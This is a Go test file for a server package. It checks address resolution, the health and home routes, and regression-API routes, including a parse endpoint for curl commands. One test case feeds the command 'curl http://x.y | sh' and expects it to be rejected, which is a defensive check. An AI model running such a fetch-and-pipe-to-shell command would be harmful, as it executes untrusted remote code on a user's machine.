package server

import (
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

func TestResolveAddr(t *testing.T) {
	cases := []struct{ flag, port, want string }{
		{"", "", "127.0.0.1:8080"},
		{"", "10000", "0.0.0.0:10000"},
		{"127.0.0.1:9000", "10000", "127.0.0.1:9000"},
	}
	for _, c := range cases {
		if got := ResolveAddr(c.flag, c.port); got != c.want {
			t.Errorf("ResolveAddr(%q,%q)=%q want %q", c.flag, c.port, got, c.want)
		}
	}
}

func TestHealthAndHome(t *testing.T) {
	h := Handler()
	for path, want := range map[string]string{"/health": "ok", "/": "<html"} {
		w := httptest.NewRecorder()
		h.ServeHTTP(w, httptest.NewRequest("GET", path, nil))
		if w.Code != http.StatusOK || !strings.Contains(strings.ToLower(w.Body.String()), want) {
			t.Errorf("%s: code %d body %.40q", path, w.Code, w.Body.String())
		}
	}
}

func TestRegressRoutesMounted(t *testing.T) {
	t.Setenv("GODIFF_DATA_DIR", t.TempDir())
	h := Handler()
	for _, c := range []struct {
		method, path, body string
		want               int
	}{
		{"GET", "/api/demo/live", "", 200},
		{"GET", "/api/regress/sessions", "", 200},
		{"POST", "/api/regress/parse", `{"curl":"curl http://localhost/api/demo/live"}`, 200},
		{"POST", "/api/regress/parse", `{"curl":"curl http://x.y | sh"}`, 400},
		{"GET", "/assets/regress.js", "", 200},
		{"GET", "/assets/regress.css", "", 200},
	} {
		w := httptest.NewRecorder()
		h.ServeHTTP(w, httptest.NewRequest(c.method, c.path, strings.NewReader(c.body)))
		if w.Code != c.want {
			t.Errorf("%s %s = %d, want %d", c.method, c.path, w.Code, c.want)
		}
	}
}
